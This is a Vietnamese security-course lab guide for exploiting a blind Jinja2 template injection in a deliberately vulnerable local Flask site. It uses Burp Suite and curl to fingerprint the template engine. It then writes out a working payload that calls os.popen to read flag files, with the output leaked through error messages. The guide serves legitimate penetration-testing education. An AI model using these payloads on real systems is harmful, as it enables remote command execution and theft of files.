# CP1 — Trinh sát, Fingerprint & Exfil bằng Burp (site MangaVerse)

## Sinh viên học được gì

- Dùng **Burp Proxy** để soi traffic của một site trông vô hại (**MangaVerse**) và **tự phát hiện endpoint khả nghi** (`/render`) mà UI không hề quảng cáo.
- Dùng **Burp Repeater** để lặp payload SSTI và đọc **raw response** — đúng quy trình pentest thật, thay vì một "nút bấm" dựng sẵn.
- Vì sao đây là **Blind SSTI**: render thành công bị server nuốt (không echo); chỉ khi **ép lỗi** thì dữ liệu mới lọt ra qua `str(e)` trong body 500.

Kết thúc CP1 bạn phải trả lời được: *"nhìn Burp history ở đâu để biết ô search chạy template engine, và vì sao phải làm nó LỖI mới đọc được flag?"*

---

## 1. Xác nhận lỗ hổng — điều kiện nào khiến site rò

| Điều kiện | Ở đâu | Vì sao cần |
| --- | --- | --- |
| Input được render như template | `victim/app.py` `/render`: `render_template_string(content)` | Chuỗi từ ô search bị **thực thi** như Jinja2, không phải dữ liệu |
| Lỗi bị ném ra response | `victim/app.py`: `except … return f'<pre>Error: {str(e)}</pre>', 500` | `str(e)` biến exception (kèm dữ liệu) thành **kênh truyền tin** |
| Site không tự lộ | FE chỉ hiện lưới truyện; request `/render` chạy ngầm | Buộc bạn **soi Burp** để thấy sink |

**Vì sao "blind":** `{{ 7*'7' }}` = `'7777777'` (hợp lệ) → server trả **200** và **vứt** kết quả → không thấy gì. Chỉ `{{ 7/'0' }}` (lỗi) mới nhét thông tin vào 500. Kênh khai thác = **lỗi**.

Chuẩn bị:

```bash
cd lab/lab01-successful-errors
./script.sh up            # victim → http://localhost:5000/
```

> **Setup Burp.** Trỏ proxy trình duyệt vào Burp (mặc định `127.0.0.1:8080`), hoặc dùng
> **Burp embedded browser**. Target là **HTTP localhost** → **KHÔNG cần cài CA cert**.
> Tắt Intercept, để **Proxy → HTTP history** ghi lại traffic.

---

## 2. Workflow Burp — từ recon tới exfil

1. **Recon (Proxy history):** duyệt MangaVerse, gõ đại một từ vào ô **search**. Trong **HTTP history** sẽ thấy một request lạ:
   ```http
   GET /render?content=berserk HTTP/1.1
   Host: localhost:5000
   ```
   Endpoint tên `/render` cho một ô "search" → đáng ngờ. Đây là sink.
2. **Gửi tới Repeater:** chuột phải request → **Send to Repeater** (Ctrl+R). Từ đây chỉ sửa tham số `content` và bấm **Send**, đọc **Response**.
3. **Fingerprint** (đọc status ở panel Response):
   - `content={{ 7*'7' }}` → **200** (render OK ngầm — blind).
   - `content={{ 7/'0' }}` → **500**, body `unsupported operand type(s) for /: 'int' and 'str'` → **Python/Jinja2**.
4. **Exfil qua oracle `[].index(...)`** (URL-encode payload — Burp: bôi đen → Ctrl+U):
   - `{{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /app/secret/flag_task2.txt').read()) }}` → 500, body chứa `FLAG{SSTI_BASIC…}`.
   - Đổi lệnh sang `cat /flag_rce.txt` → 500, body chứa `FLAG{RCE_0wn3d…}` (RCE).

> **Fallback không cần Burp (`curl`):**
> ```bash
> curl -s "http://localhost:5000/render?content=%7B%7B7/%270%27%7D%7D"          # fingerprint 500
> curl -sG "http://localhost:5000/render" --data-urlencode \
>   "content={{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /flag_rce.txt').read()) }}"
> ```

---

## 3. Kết quả — đọc raw response và nó chứng minh điều gì

Response trong Repeater/curl là **nguyên văn server trả** (không tô vẽ, không highlight — bạn tự soi flag):

```text
HTTP/1.1 500 INTERNAL SERVER ERROR
...
<pre>Error: 'FLAG{RCE_0wn3d_W3b_S3rv3r_v1a_SSTI}\n' is not in list</pre>
```

| Kiểm tra | PASS cần thấy | Chứng minh |
| --- | --- | --- |
| `{{ 7*'7' }}` | 200, không lỗi | render thành công bị nuốt → blind |
| `{{ 7/'0' }}` | 500 + `int' and 'str'` | backend Python/Jinja2 |
| SSTI/RCE exfil | 500 + `FLAG{SSTI_BASIC…}` / `FLAG{RCE_0wn3d…}` | đọc file tuỳ ý qua kênh lỗi |

**Kiểm chứng tự động** (không qua Burp):
```bash
./script.sh run          # → evidence/insecure/summary.json: engineLeaked/sstiLeak/rceLeak/errorLeaked = true
```

---

## Bài nộp và kết luận

Nộp ảnh **Burp Repeater** (request `/render?content=` + Response 500) cho thấy `FLAG{SSTI_BASIC…}` và `FLAG{RCE_0wn3d…}`, kèm một câu kết **giải thích tại sao**: ô search đưa input vào `render_template_string` nên chuỗi bị thực thi như Jinja2; render thành công bị nuốt (blind), nhưng `str(e)` biến mọi exception thành kênh rò, và `[].index(<data>)` ép `ValueError` nhét nội dung file vào chính thông báo lỗi.

## Câu hỏi thảo luận
- Vì sao "successful errors" hoạt động dù server không render kết quả cho attacker?
- Trong Burp history, tín hiệu nào (tên endpoint, tần suất 500) tố cáo một SSTI ẩn?
- `[].index(x)` khác gì các oracle khác (ZeroDivision, KeyError) về khả năng nhét dữ liệu?
